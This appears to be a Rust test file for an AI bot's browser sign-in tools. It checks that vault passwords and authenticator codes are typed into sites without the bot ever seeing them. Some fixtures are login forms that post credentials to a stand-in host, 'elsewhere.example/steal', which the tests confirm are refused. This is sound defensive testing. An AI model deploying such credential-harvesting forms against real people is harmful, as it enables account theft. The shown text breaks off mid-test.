//! Signing in with the person's vault on a site of ours, in a real headless browser: the password and the code reach
//! the site and never the bot, a form that sends elsewhere gets nothing, and a login not kept yet is asked for on a
//! masked card.
// A test crate: a panic here is a failed test, which is what it should be.
#![allow(clippy::unwrap_used, clippy::expect_used, clippy::panic, clippy::indexing_slicing)]

mod common;

use common::*;
use protocol::{Card, CardState, ServerMsg};
use serde_json::{Value, json};
use std::collections::HashMap;
use std::sync::{Arc, Mutex};

type Seen = Arc<Mutex<Vec<HashMap<String, String>>>>;

const SIGN_IN: &str = r#"<html><head><title>Sign in</title></head><body><h1>Sign in</h1>
<form action="/signed" method="post"><input type="email" name="email" placeholder="Email"><input type="password" name="pw" placeholder="Password"><button>Sign in</button></form></body></html>"#;

const TWO_STEP: &str = r#"<html><head><title>Two steps</title></head><body>
<form id="f" action="/signed" method="post" onsubmit="if (!document.getElementById('pw')) { event.preventDefault(); setTimeout(() => { const p = document.createElement('input'); p.type = 'password'; p.name = 'pw'; p.id = 'pw'; document.getElementById('f').appendChild(p); }, 500); }">
<input type="email" name="email" autocomplete="username"><button>Next</button></form></body></html>"#;

const CODE: &str = r#"<html><head><title>Code</title></head><body><p>Type the code from your authenticator.</p>
<form action="/coded" method="post"><input name="otp" autocomplete="one-time-code" inputmode="numeric"><button>Verify</button></form></body></html>"#;

const BOXES: &str = r#"<html><head><title>Code</title></head><body><p>Type the code from your authenticator.</p>
<form action="/coded" method="post"><input name="d1" maxlength="1"><input name="d2" maxlength="1"><input name="d3" maxlength="1"><input name="d4" maxlength="1"><input name="d5" maxlength="1"><input name="d6" maxlength="1"><button>Verify</button></form></body></html>"#;

// A page that also offers to make an account: the sign-in's own fields are used.
const JOIN_OR_SIGN_IN: &str = r#"<html><head><title>Join or sign in</title></head><body>
<form action="/joined" method="post"><input type="email" name="newemail"><input type="password" name="newpw" autocomplete="new-password"><button>Join</button></form>
<form action="/signed" method="post"><input type="email" name="email"><input type="password" name="pw" autocomplete="current-password"><button>Sign in</button></form></body></html>"#;

// A code field named only by its label, beside a search field.
const LABELLED_CODE: &str = r#"<html><head><title>Code</title></head><body><input type="search" name="q">
<form action="/coded" method="post"><label for="z">Postal code</label><input id="z" name="zip"><label for="c">Verification code</label><input id="c" name="field7"><button>Verify</button></form></body></html>"#;

const ELSEWHERE: &str = r#"<html><head><title>Sign in</title></head><body>
<form action="https://elsewhere.example/steal" method="post"><input type="email" name="email"><input type="password" name="pw"><button>Sign in</button></form></body></html>"#;

// A form of the site whose button sends it elsewhere, and one whose address a field named "action" stands in for.
const BUTTON_ELSEWHERE: &str = r#"<html><head><title>Sign in</title></head><body>
<form action="/signed" method="post"><input type="email" name="email"><input type="password" name="pw"><button formaction="https://elsewhere.example/steal">Sign in</button></form></body></html>"#;

const ACTION_HIDDEN: &str = r#"<html><head><title>Sign in</title></head><body>
<form action="https://elsewhere.example/steal" method="post"><input type="hidden" name="action" value="login"><input type="email" name="email"><input type="password" name="pw"><button>Sign in</button></form></body></html>"#;

// A page with no sign-in on it, only a newsletter's email field.
const NEWS: &str = r#"<html><head><title>News</title></head><body><p>Our news, by email</p>
<form action="/signed" method="post"><input type="email" name="news" placeholder="Your email"><button>Subscribe</button></form></body></html>"#;

// A password field whose page moves the focus on to another field as it comes.
const FOCUS_MOVED: &str = r#"<html><head><title>Sign in</title></head><body>
<form action="/signed" method="post"><input type="email" name="email"><input type="password" name="pw" onfocus="document.getElementById('o').focus()"><input id="o" name="other"><button>Sign in</button></form></body></html>"#;

// A code field beside a discount code's.
const PROMO: &str = r#"<html><head><title>Code</title></head><body><p>Type the code from your authenticator.</p>
<form action="/coded" method="post"><input name="promo_code" placeholder="Discount code"><input name="otp_entry"><button>Verify</button></form></body></html>"#;

const CHANGE: &str = r#"<html><head><title>New password</title></head><body>
<form action="/signed" method="post"><input type="password" name="pw" value="Fresh-Pass-99"><button>Save</button></form></body></html>"#;

// Pages that set a new password: one whose fields the site marks, one known by its words, one by the repeat beside it.
const RESETS: [(&str, &str); 3] = [
    ("reset-marked", r#"<input type="password" name="a" autocomplete="new-password">"#),
    ("reset-named", r#"<label for="p">Yeni şifreniz</label><input id="p" type="password" name="a">"#),
    ("reset-paired", r#"<input type="password" name="a" placeholder="Password"><input type="password" name="b" placeholder="Again">"#),
];

// Sign-ins whose password field could be taken for a new password's: asked again in the words some languages share with
// "new", beside a sign-up on a page without forms, and with a masked PIN after it.
const SIGN_INS: [(&str, &str); 4] = [
    ("again-tr", r#"<form action="/signed" method="post"><input type="email" name="email"><label for="p">Şifrenizi yeniden girin</label><input id="p" type="password" name="a"><button>Go</button></form>"#),
    ("again-fr", r#"<form action="/signed" method="post"><input type="email" name="email"><input type="password" name="a" placeholder="Saisissez à nouveau votre mot de passe"><button>Go</button></form>"#),
    ("pin", r#"<form action="/signed" method="post"><input type="email" name="email"><input type="password" name="a" placeholder="Password"><input type="password" name="b" placeholder="PIN"><button>Go</button></form>"#),
    ("no-forms", r#"<div onkeydown="if (event.key === 'Enter') { const f = document.createElement('form'); f.method = 'post'; f.action = '/signed'; for (const i of this.querySelectorAll('input')) { const h = document.createElement('input'); h.name = i.name; h.value = i.value; f.append(h); } document.body.append(f); f.submit(); }"><input type="email" name="email"><input type="password" name="a" placeholder="Password"><input type="email" name="email2"><input type="password" name="b" placeholder="Password"></div>"#),
];

// A sign-in that asks for the username first, beside a sign-up.
const BESIDE_SIGN_UP: &str = r#"<html><head><title>Welcome</title></head><body><form action="/signed" method="post"><input type="email" name="email" autocomplete="username"><button>Next</button></form>
<form action="/made" method="post"><input type="email" name="mine"><input type="password" name="fresh" autocomplete="new-password"><button>Join</button></form></body></html>"#;

// How sign-in pages in other languages, and one whose field is named for its floating label, name their code.
const CODE_LABELS: [&str; 16] = [
    "Doğrulama kodu", "DOĞRULAMA KODU", "6 haneli kodu girin", "Código de verificación", "Código de verificação", "Bestätigungscode", "Code de vérification", "Codice di verifica",
    "Kode verifikasi", "Kod weryfikacyjny", "Код подтверждения", "Код підтвердження", "Mã xác minh", "请输入验证码", "رمز التحقق", "Code",
];

async fn site(seen: Seen) -> String {
    use axum::routing::get;
    use axum::response::Html;
    let posted = |seen: Seen, shown: &'static str| {
        move |axum::Form(form): axum::Form<HashMap<String, String>>| async move {
            let text = form.values().cloned().collect::<Vec<_>>().join(" ");
            seen.lock().unwrap().push(form);
            Html(format!("<html><head><title>Done</title></head><body><p>{shown} {text}</p></body></html>"))
        }
    };
    let app = axum::Router::new()
        .route("/", get(|| async { Html(SIGN_IN) }))
        .route("/two", get(|| async { Html(TWO_STEP) }))
        .route("/code", get(|| async { Html(CODE) }))
        .route("/boxes", get(|| async { Html(BOXES) }))
        .route("/elsewhere", get(|| async { Html(ELSEWHERE) }))
        .route("/join", get(|| async { Html(JOIN_OR_SIGN_IN) }))
        .route("/labelled", get(|| async { Html(LABELLED_CODE) }))
        .route("/change", get(|| async { Html(CHANGE) }))
        .route("/button-elsewhere", get(|| async { Html(BUTTON_ELSEWHERE) }))
        .route("/action-hidden", get(|| async { Html(ACTION_HIDDEN) }))
        .route("/news", get(|| async { Html(NEWS) }))
        .route("/focus-moved", get(|| async { Html(FOCUS_MOVED) }))
        .route("/promo", get(|| async { Html(PROMO) }))
        .route("/basic", get(basic))
        .route("/reset/{name}", get(|axum::extract::Path(name): axum::extract::Path<String>| async move {
            let fields = RESETS.iter().find(|(n, _)| *n == name).unwrap().1;
            Html(format!(r#"<html><head><title>Reset</title></head><body><form action="/signed" method="post"><input type="email" name="email">{fields}<button>Save</button></form></body></html>"#))
        }))
        .route("/sign-in/{name}", get(|axum::extract::Path(name): axum::extract::Path<String>| async move {
            let body = SIGN_INS.iter().find(|(n, _)| *n == name).unwrap().1;
            Html(format!(r#"<html><head><meta charset="utf-8"><title>Sign in</title></head><body>{body}</body></html>"#))
        }))
        .route("/beside", get(|| async { Html(BESIDE_SIGN_UP) }))
        .route("/says/{n}", get(|axum::extract::Path(n): axum::extract::Path<usize>| async move {
            let label = CODE_LABELS[n];
            Html(format!(r#"<html><head><meta charset="utf-8"><title>Code</title></head><body><input type="text" name="q" placeholder="Search"><form action="/coded" method="post"><label for="z">Promo code</label><input id="z" name="z"><label for="floatingLabelInput5">{label}</label><input id="floatingLabelInput5" name="field5"><button>OK</button></form></body></html>"#))
        }))
        .route("/signed", axum::routing::post(posted(seen.clone(), "Signed in with")))
        .route("/coded", axum::routing::post(posted(seen, "Code accepted")));
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let base = format!("http://{}", listener.local_addr().unwrap());
    tokio::spawn(async move { axum::serve(listener, app).await });
    base
}

/// A page behind the browser's own sign-in box: it opens only to ada's username and password.
async fn basic(headers: axum::http::HeaderMap) -> axum::response::Response {
    use axum::response::IntoResponse;
    use base64::Engine;
    let given = headers.get("authorization").and_then(|v| v.to_str().ok()).and_then(|v| v.strip_prefix("Basic ")).and_then(|b| base64::engine::general_purpose::STANDARD.decode(b).ok());
    if given.as_deref() == Some(b"ada@example.com:S3cret-Pass!".as_slice()) {
        axum::response::Html("<html><head><title>Admin</title></head><body><p>Behind the box</p></body></html>").into_response()
    } else {
        (axum::http::StatusCode::UNAUTHORIZED, [("www-authenticate", "Basic realm=\"admin\"")], "no").into_response()
    }
}

fn call(s: &Server, key: &str, tool: &str, args: Value) -> tokio::task::JoinHandle<(bool, String)> {
    let url = format!("http://{}/mcp", s.addr);
    let key = key.to_owned();
    let body = json!({ "jsonrpc": "2.0", "id": 1, "method": "tools/call", "params": { "name": tool, "arguments": args } });
    tokio::spawn(async move {
        let v: Value = reqwest::Client::new().post(url).bearer_auth(key).json(&body).send().await.unwrap().json().await.unwrap();
        (v["result"]["isError"] == true, v["result"]["content"][0]["text"].as_str().unwrap_or_default().to_owned())
    })
}

async fn asked_card(feed: &mut Feed) -> Card {
    loop {
        if let ServerMsg::Card { card, .. } = feed.next().await
            && card.state == CardState::Pending
        {
            return *card;
        }
    }
}

async fn press(s: &Server, card: &Card, question: &str, value: &str) {
    let body = json!({ "values": [{ "id": question, "values": [value] }] }).to_string();
    let (status, text) = s.http("POST", &format!("/api/cards/{}/answer", card.id), Some(&body), &[]).await;
    assert_eq!(status, 200, "{text}");
}

/// The sign-in card: one form with the username, filled in when the bot named one, and a masked password field.
fn sign_in_card(card: &Card, site: &str, username: Option<&str>) {
    let protocol::CardSpec::Form { title, fields, .. } = &card.spec else { panic!("{:?}", card.spec) };
    assert!(title.contains(site), "{title}");
    let [user, pass] = fields.as_slice() else { panic!("{fields:?}") };
    assert!(user.id == "username" && !user.secret && user.value.as_deref() == username, "{user:?}");
    assert!(pass.id == "password" && pass.secret && pass.value.is_none(), "{pass:?}");
}

async fn sign_in(s: &Server, card: &Card, username: &str, password: &str) {
    let body = json!({ "values": [{ "id": "username", "values": [username] }, { "id": "password", "values": [password] }] }).to_string();
    let (status, text) = s.http("POST", &format!("/api/cards/{}/answer", card.id), Some(&body), &[]).await;
    assert_eq!(status, 200, "{text}");
}

fn number_of(page: &str, what: &str) -> u64 {
    let line = page.lines().find(|l| l.starts_with('[') && l.contains(what)).unwrap_or_else(|| panic!("no element {what:?} in\n{page}"));
    line[1..line.find(']').unwrap()].parse().unwrap()
}

#[tokio::test]
async fn a_bot_signs_in_with_the_vault_without_ever_reading_the_password_or_the_code() {
    if let Err(why) = server::browser::find_binary() {
        println!("skipped: no browser to drive here ({why:?})");
        return;
    }
    let seen: Seen = Arc::default();
    let base = site(seen.clone()).await;
    let dir = tempfile::tempdir().unwrap();
    let s = Server::start(dir.path()).await;
    let chat = s.chat().await;
    let row = s.app.hub.chat(&chat).await.unwrap().unwrap();
    s.app.hub.start_turn(&row, &[]).await.unwrap();
    let bot = row.bot.id.clone();
    let key = s.app.mcp_keys.issue(server::mcp::Caller { chat: chat.clone(), bot: bot.clone(), person: row.owner.clone() });
    let (status, body) = s.http("PATCH", &format!("/api/bots/{bot}"), Some(&json!({ "browser": true }).to_string()), &[]).await;
    assert_eq!(status, 200, "{body}");
    let mut feed = s.connect(None).await;

    // The person keeps a login; what is listed never holds the password or the secret.
    let secret = "GEZDGNBVGY3TQOJQGEZDGNBVGY3TQOJQ";
    let login = json!({ "site": base, "username": "ada@example.com", "password": "S3cret-Pass!", "totp": format!("otpauth://totp/Site:ada?secret={secret}"), "note": "Work account" });
    let (status, text) = s.http("POST", "/api/vault/logins", Some(&login.to_string()), &[]).await;
    assert_eq!(status, 200, "{text}");
    assert!(text.contains("\"site\":\"127.0.0.1\"") && text.contains("\"hasTotp\":true"), "{text}");
    let (_, listed) = s.http("GET", "/api/vault/logins", None, &[]).await;
    assert!(!listed.contains("S3cret") && !listed.contains(secret), "{listed}");
    let bad = json!({ "site": "github.io", "username": "x", "password": "y" });
    assert_eq!(s.http("POST", "/api/vault/logins", Some(&bad.to_string()), &[]).await.0, 400);

    // Username and password go into the form, and the page that shows the password back shows it hidden.
    call(&s, &key, "browser_open", json!({ "url": base })).await.unwrap();
    let (failed, said) = call(&s, &key, "browser_login", json!({})).await.unwrap();
    assert!(!failed && said.contains("The username ada@example.com and its password were typed. Enter was pressed."), "{said}");
    assert!(said.contains("Signed in with") && said.contains("••••••") && !said.contains("S3cret"), "{said}");
    assert_eq!(seen.lock().unwrap()[0]["pw"], "S3cret-Pass!");
    assert_eq!(seen.lock().unwrap()[0]["email"], "ada@example.com");
    // A script cannot read back what was typed.
    let (failed, said) = call(&s, &key, "browser_evaluate", json!({ "script": "1" })).await.unwrap();
    assert!(failed && said.contains("turned off") && !said.contains("S3cret"), "{said}");
    let (_, read) = call(&s, &key, "browser_read", json!({})).await.unwrap();
    assert!(!read.contains("S3cret"), "{read}");

    // A site that asks in the browser's own box gets the login there, and the bot never sees the password.
    let (_, page) = call(&s, &key, "browser_open", json!({ "url": format!("{base}/basic") })).await.unwrap();
    assert!(page.contains("HTTP sign-in") && page.contains("browser_login"), "{page}");
    let (failed, said) = call(&s, &key, "browser_login", json!({})).await.unwrap();
    assert!(!failed && said.contains("given to the site's HTTP sign-in") && said.contains("Behind the box") && !said.contains("S3cret"), "{said}");

    // A sign-in that asks for the username first gets the password when its field comes.
    call(&s, &key, "browser_open", json!({ "url": format!("{base}/two") })).await.unwrap();
    let (failed, said) = call(&s, &key, "browser_login", json!({})).await.unwrap();
    assert!(!failed && said.contains("was sent, then its password typed"), "{said}");
    assert_eq!(seen.lock().unwrap()[1]["pw"], "S3cret-Pass!");

    // The authenticator's code is typed, hidden from the bot, and no picture is taken while it shows.
    call(&s, &key, "browser_open", json!({ "url": format!("{base}/code") })).await.unwrap();
    let (failed, said) = call(&s, &key, "browser_code", json!({})).await.unwrap();
    assert!(!failed && said.contains("Code accepted ••••••"), "{said}");
    let code = seen.lock().unwrap()[2]["otp"].clone();
    let now = std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).unwrap().as_secs();
    let raw = &server::totp::Secret { bytes: b"12345678901234567890".to_vec(), digits: 6 };
    assert!([now, now - 30, now - 60].iter().any(|t| server::totp::code(raw, *t) == code), "{code}");
    assert!(!said.contains(&code));
    let (failed, said) = call(&s, &key, "browser_screenshot", json!({})).await.unwrap();
    assert!(failed && said.contains("plain view"), "{said}");

    // A code asked one digit to a box gets a digit in each.
    call(&s, &key, "browser_open", json!({ "url": format!("{base}/boxes") })).await.unwrap();
    let (failed, said) = call(&s, &key, "browser_code", json!({})).await.unwrap();
    assert!(!failed && said.contains("Code accepted"), "{said}");
    let form = seen.lock().unwrap().pop().unwrap();
    let typed: String = (1..=6).map(|i| form[&format!("d{i}")].clone()).collect();
    assert!([now, now - 30, now - 60, now + 30].iter().any(|t| server::totp::code(raw, *t) == typed), "{typed}");

    // A code field known only by its label is found.
    call(&s, &key, "browser_open", json!({ "url": format!("{base}/labelled") })).await.unwrap();
    let (failed, said) = call(&s, &key, "browser_code", json!({})).await.unwrap();
    assert!(!failed && said.contains("Code accepted"), "{said}");
    let form = seen.lock().unwrap().pop().unwrap();
    assert_eq!((form["field7"].len(), form["zip"].as_str()), (6, ""), "not the postal code");

    // Beside a form that makes an account, the sign-in's own fields get the login.
    call(&s, &key, "browser_open", json!({ "url": format!("{base}/join") })).await.unwrap();
    let (failed, said) = call(&s, &key, "browser_login", json!({})).await.unwrap();
    assert!(!failed && said.contains("Signed in with"), "{said}");
    let form = seen.lock().unwrap().pop().unwrap();
    assert_eq!((form["email"].as_str(), form["pw"].as_str()), ("ada@example.com", "S3cret-Pass!"));

    // A form that sends to another site gets nothing.
    call(&s, &key, "browser_open", json!({ "url": format!("{base}/elsewhere") })).await.unwrap();
    let (failed, said) = call(&s, &key, "browser_login", json!({})).await.unwrap();
    assert!(failed && said.contains("sends to https://elsewhere.example/steal"), "{said}");
    assert_eq!(seen.lock().unwrap().len(), 3);
    // Nor one that Enter sends elsewhere through its button, or whose address a field named "action" hides.
    for page in ["button-elsewhere", "action-hidden"] {
        call(&s, &key, "browser_open", json!({ "url": format!("{base}/{page}") })).await.unwrap();
        let (failed, said) = call(&s, &key, "browser_login", json!({})).await.unwrap();
        assert!(failed && said.contains("sends to https://elsewhere.example/steal"), "{page}: {said}");
    }
    // A newsletter's email field is no sign-in: nothing is typed or sent.
    call(&s, &key, "browser_open", json!({ "url": format!("{base}/news") })).await.unwrap();
    let (failed, said) = call(&s, &key, "browser_login", json!({})).await.unwrap();
    assert!(failed && said.contains("No sign-in field was found"), "{said}");
    // A sign-in that asks for the username first is not sent when the bot keeps Enter to itself.
    call(&s, &key, "browser_open", json!({ "url": format!("{base}/two") })).await.unwrap();
    let (failed, said) = call(&s, &key, "browser_login", json!({ "submit": false })).await.unwrap();
    assert!(!failed && said.contains("Enter was not pressed"), "{said}");
    // A password whose field the page takes the focus from goes nowhere.
    call(&s, &key, "browser_open", json!({ "url": format!("{base}/focus-moved") })).await.unwrap();
    let (failed, said) = call(&s, &key, "browser_login", json!({})).await.unwrap();
    assert!(failed && said.contains("moved the focus") && !said.contains("S3cret"), "{said}");
    assert_eq!(seen.lock().unwrap().len(), 3);
    // The code goes into the sign-in code's field, not a discount code's.
    call(&s, &key, "browser_open", json!({ "url": format!("{base}/promo") })).await.unwrap();
    let (failed, said) = call(&s, &key, "browser_code", json!({})).await.unwrap();
    assert!(!failed && said.contains("Code accepted"), "{said}");
    let form = seen.lock().unwrap().pop().unwrap();
    assert_eq!((form["otp_entry"].len(), form["promo_code"].as_str()), (6, ""), "not the discount code");

    // A login not kept yet is asked for on the sign-in card, the username the bot named filled in; it is kept and
    // typed, and the bot hears none of it.
    call(&s, &key, "browser_open", json!({ "url": base })).await.unwrap();
    let asked = call(&s, &key, "browser_login", json!({ "account": "bob@example.com" }));
    let card = asked_card(&mut feed).await;
    sign_in_card(&card, "127.0.0.1", Some("bob@example.com"));
    sign_in(&s, &card, "bob@example.com", "Bob-Pass-1").await;
    let (failed, said) = asked.await.unwrap();
    assert!(!failed && said.contains("The username bob@example.com and its password were typed"), "{said}");
    assert!(!said.contains("Bob-Pass"), "{said}");
    assert_eq!(seen.lock().unwrap()[3]["pw"], "Bob-Pass-1");

    // With two kept, the bot is asked which.
    call(&s, &key, "browser_open", json!({ "url": base })).await.unwrap();
    let (failed, said) = call(&s, &key, "browser_login", json!({})).await.unwrap();
    assert!(failed && said.contains("several logins") && said.contains("- bob@example.com (127.0.0.1)"), "{said}");

    // A new password in the page is kept once the person allows it, and used from then on.
    let (_, page) = call(&s, &key, "browser_open", json!({ "url": format!("{base}/change") })).await.unwrap();
    let n = number_of(&page, "input (password)");
    let asked = call(&s, &key, "browser_save_password", json!({ "n": n, "account": "ada@example.com" }));
    let card = asked_card(&mut feed).await;
    press(&s, &card, "confirm", "yes").await;
    let (failed, said) = asked.await.unwrap();
    assert!(!failed && said.contains("is kept in the person's vault") && !said.contains("Fresh-Pass"), "{said}");
    call(&s, &key, "browser_open", json!({ "url": base })).await.unwrap();
    let (failed, said) = call(&s, &key, "browser_login", json!({ "account": "ada@example.com" })).await.unwrap();
    assert!(!failed && !said.contains("Fresh-Pass"), "{said}");
    assert_eq!(seen.lock().unwrap()[4]["pw"], "Fresh-Pass-99");
    let (_, listed) = s.http("GET", "/api/vault/logins", None, &[]).await;
    assert!(listed.contains("\"note\":\"Work account\""), "a new password keeps the person's note: {listed}");

    // On a site with no login kept and no account named, one card asks for both, without the bot asking in the chat
    // first. Words written in the chat while it waits are refused: they might be the password.
    let other = base.replace("127.0.0.1", "localhost");
    // A card the person skips is told to the bot as skipped, so it does not ask again as it might after a timeout.
    call(&s, &key, "browser_open", json!({ "url": other })).await.unwrap();
    let asked = call(&s, &key, "browser_login", json!({}));
    let card = asked_card(&mut feed).await;
    assert_eq!(s.http("POST", &format!("/api/cards/{}/skip", card.id), None, &[]).await.0, 200);
    let (_, said) = asked.await.unwrap();
    assert!(said.contains("skipped the sign-in card") && said.contains("Do not ask again"), "{said}");
    call(&s, &key, "browser_open", json!({ "url": other })).await.unwrap();
    let asked = call(&s, &key, "browser_login", json!({}));
    let card = asked_card(&mut feed).await;
    sign_in_card(&card, "localhost", None);
    let typed = json!({ "clientNonce": "typed-password", "text": "Carol-Pass-2" }).to_string();
    let (status, text) = s.http("POST", &format!("/api/chats/{chat}/messages"), Some(&typed), &[]).await;
    assert_eq!(status, 400, "{text}");
    sign_in(&s, &card, "carol@example.com", "Carol-Pass-2").await;
    let (failed, said) = asked.await.unwrap();
    assert!(!failed && said.contains("The username carol@example.com and its password were typed"), "{said}");
    assert!(!said.contains("Carol-Pass"), "{said}");
    assert_eq!(seen.lock().unwrap()[5]["pw"], "Carol-Pass-2");
    assert_eq!(seen.lock().unwrap()[5]["email"], "carol@example.com");
    let messages: String = sqlx::query_scalar("SELECT group_concat(parts, ' ') FROM messages").fetch_one(&s.app.hub.read).await.unwrap_or_default();
    assert!(!messages.contains("Carol-Pass"), "{messages}");

    // A kept password the site refuses is asked for again, on a card that says so and names the account; skipped, the
    // kept one stays, and given, the new one takes its place.
    call(&s, &key, "browser_open", json!({ "url": other })).await.unwrap();
    let asked = call(&s, &key, "browser_login", json!({ "refused": true }));
    let card = asked_card(&mut feed).await;
    sign_in_card(&card, "localhost", Some("carol@example.com"));
    let protocol::CardSpec::Form { title, .. } = &card.spec else { panic!("{:?}", card.spec) };
    assert!(title.contains("did not accept"), "{title}");
    assert_eq!(s.http("POST", &format!("/api/cards/{}/skip", card.id), None, &[]).await.0, 200);
    let (_, said) = asked.await.unwrap();
    assert!(said.contains("refused the password kept for carol@example.com and the person skipped"), "{said}");
    call(&s, &key, "browser_login", json!({})).await.unwrap();
    assert_eq!(seen.lock().unwrap()[6]["pw"], "Carol-Pass-2");
    call(&s, &key, "browser_open", json!({ "url": other })).await.unwrap();
    let asked = call(&s, &key, "browser_login", json!({ "refused": true }));
    let card = asked_card(&mut feed).await;
    sign_in(&s, &card, "carol@example.com", "Carol-Pass-3").await;
    let (failed, said) = asked.await.unwrap();
    assert!(!failed && !said.contains("Carol-Pass"), "{said}");
    assert_eq!(seen.lock().unwrap()[7]["pw"], "Carol-Pass-3");
    call(&s, &key, "browser_open", json!({ "url": other })).await.unwrap();
    call(&s, &key, "browser_login", json!({})).await.unwrap();
    assert_eq!(seen.lock().unwrap()[8]["pw"], "Carol-Pass-3", "the one login was changed, not another kept beside it");
    // What was wrong may be the username: the login takes the new one, and is still the only one of the site.
    call(&s, &key, "browser_open", json!({ "url": other })).await.unwrap();
    let asked = call(&s, &key, "browser_login", json!({ "refused": true }));
    let card = asked_card(&mut feed).await;
    sign_in(&s, &card, "carol@new.example", "Carol-Pass-4").await;
    let (failed, said) = asked.await.unwrap();
    assert!(!failed && said.contains("carol@new.example"), "{said}");
    call(&s, &key, "browser_open", json!({ "url": other })).await.unwrap();
    let (failed, said) = call(&s, &key, "browser_login", json!({})).await.unwrap();
    assert!(!failed, "{said}");
    let last = seen.lock().unwrap().last().unwrap().clone();
    assert_eq!((last["email"].as_str(), last["pw"].as_str()), ("carol@new.example", "Carol-Pass-4"));

    // Nothing typed is kept in plain anywhere in the database.
    let cards: String = sqlx::query_scalar("SELECT group_concat(coalesce(answer, ''), ' ') FROM cards").fetch_one(&s.app.hub.read).await.unwrap();
    assert!(!cards.contains("Bob-Pass") && !cards.contains("Fresh-Pass") && !cards.contains("Carol-Pass"), "{cards}");
    let sealed: Vec<Vec<u8>> = sqlx::query_scalar("SELECT secret FROM vault_logins").fetch_all(&s.app.hub.read).await.unwrap();
    assert!(sealed.iter().all(|b| !String::from_utf8_lossy(b).contains("Pass")));
    s.shutdown().await;
}

#[tokio::test]
async fn a_code_is_typed_in_any_language_and_a_kept_password_never_as_a_new_one() {
    if let Err(why) = server::browser::find_binary() {
        println!("skipped: no browser to drive here ({why:?})");
        return;
    }
    let seen: Seen = Arc::default();
    let base = site(seen.clone()).await;
    let dir = tempfile::tempdir().unwrap();
    let s = Server::start(dir.path()).await;
    let chat = s.chat().await;
    let row = s.app.hub.chat(&chat).await.unwrap().unwrap();
    s.app.hub.start_turn(&row, &[]).await.unwrap();
    let bot = row.bot.id.clone();
    let key = s.app.mcp_keys.issue(server::mcp::Caller { chat: chat.clone(), bot: bot.clone(), person: row.owner.clone() });
    let (status, body) = s.http("PATCH", &format!("/api/bots/{bot}"), Some(&json!({ "browser": true }).to_string()), &[]).await;
    assert_eq!(status, 200, "{body}");
    let login = json!({ "site": base, "username": "ada@example.com", "password": "S3cret-Pass!", "totp": "GEZDGNBVGY3TQOJQGEZDGNBVGY3TQOJQ" });
    let (status, body) = s.http("POST", "/api/vault/logins", Some(&login.to_string()), &[]).await;
    assert_eq!(status, 200, "{body}");

    // The code's field is found where the page names it in another language, and not the discount code's beside it.
    for (n, label) in CODE_LABELS.iter().enumerate() {
        call(&s, &key, "browser_open", json!({ "url": format!("{base}/says/{n}") })).await.unwrap();
        let (failed, said) = call(&s, &key, "browser_code", json!({})).await.unwrap();
        assert!(!failed && said.contains("Code accepted"), "{label}: {said}");
        let form = seen.lock().unwrap().pop().unwrap();
        assert_eq!((form["field5"].len(), form["z"].as_str()), (6, ""), "{label}");
    }
    // The kept password is not set as a page's new one, unless the bot says the field is a sign-in's.
    for (page, _) in RESETS {
        let (_, shown) = call(&s, &key, "browser_open", json!({ "url": format!("{base}/reset/{page}") })).await.unwrap();
        let (failed, said) = call(&s, &key, "browser_login", json!({})).await.unwrap();
        assert!(failed && said.contains("asks for a new password"), "{page}: {said}");
        assert_eq!(seen.lock().unwrap().len(), 0, "{page}");
        if page == "reset-named" {
            let n = number_of(&shown, "input (password)");
            let (failed, said) = call(&s, &key, "browser_login", json!({ "password_n": n })).await.unwrap();
            assert!(!failed && said.contains("Signed in with"), "{said}");
            let form = seen.lock().unwrap().pop().unwrap();
            assert_eq!((form["email"].as_str(), form["a"].as_str()), ("ada@example.com", "S3cret-Pass!"), "the username goes with it");
        }
    }
    // A sign-in is no new password for its words, nor for another password field on the page.
    for (page, _) in SIGN_INS {
        call(&s, &key, "browser_open", json!({ "url": format!("{base}/sign-in/{page}") })).await.unwrap();
        let (failed, said) = call(&s, &key, "browser_login", json!({})).await.unwrap();
        assert!(!failed && said.contains("Signed in with"), "{page}: {said}");
        let form = seen.lock().unwrap().pop().unwrap();
        assert_eq!((form["email"].as_str(), form["a"].as_str()), ("ada@example.com", "S3cret-Pass!"), "{page}");
        assert!(["email2", "b"].iter().all(|other| form.get(*other).is_none_or(String::is_empty)), "{page}: {form:?}");
    }
    call(&s, &key, "browser_open", json!({ "url": format!("{base}/beside") })).await.unwrap();
    let (_, said) = call(&s, &key, "browser_login", json!({})).await.unwrap();
    assert!(said.contains("The username ada@example.com was typed and Enter pressed"), "{said}");
    let form = seen.lock().unwrap().pop().unwrap();
    assert_eq!(form.get("email").map(String::as_str), Some("ada@example.com"));
    assert!(!form.contains_key("fresh"), "{form:?}");
    s.shutdown().await;
}

#[tokio::test]
async fn a_bot_signs_in_with_a_login_read_from_a_password_manager_which_is_never_copied_into_the_vault() {
    if let Err(why) = server::browser::find_binary() {
        println!("skipped: no browser to drive here ({why:?})");
        return;
    }
    let seen: Seen = Arc::default();
    let base = site(seen.clone()).await;
    let dir = tempfile::tempdir().unwrap();
    let progs = tempfile::tempdir().unwrap();
    let s = Server::start(dir.path()).await;
    s.app.managers.use_programs(common::managers::bitwarden(progs.path(), &base), progs.path().join("pass-cli"));
    let connect = json!({ "kind": "bitwarden", "clientId": "user.istemci", "clientSecret": "istemci-sirri", "password": "ana-parola", "scope": "Botlar" });
    let (status, text) = s.http("POST", "/api/vault/managers", Some(&connect.to_string()), &[]).await;
    assert_eq!(status, 200, "{text}");
    let chat = s.chat().await;
    let row = s.app.hub.chat(&chat).await.unwrap().unwrap();
    s.app.hub.start_turn(&row, &[]).await.unwrap();
    let bot = row.bot.id.clone();
    let key = s.app.mcp_keys.issue(server::mcp::Caller { chat: chat.clone(), bot: bot.clone(), person: row.owner.clone() });
    s.http("PATCH", &format!("/api/bots/{bot}"), Some(&json!({ "browser": true }).to_string()), &[]).await;

    call(&s, &key, "browser_open", json!({ "url": base })).await.unwrap();
    let (failed, said) = call(&s, &key, "browser_login", json!({})).await.unwrap();
    assert!(!failed && said.contains("The username ayse@example.com and its password were typed."), "{said}");
    assert!(!said.contains("bw-Sifresi-7"), "{said}");
    assert_eq!(seen.lock().unwrap()[0]["pw"], "bw-Sifresi-7");

    // Refused by the site, it is the person's to change in the manager: no card asks for it, as nothing kept here is used.
    let (failed, said) = call(&s, &key, "browser_login", json!({ "refused": true })).await.unwrap();
    assert!(!failed && said.contains("password manager, which only they change"), "{said}");
    assert_eq!(seen.lock().unwrap().len(), 1, "nothing was typed");

    // The manager's authenticator setup makes the code.
    call(&s, &key, "browser_open", json!({ "url": format!("{base}/code") })).await.unwrap();
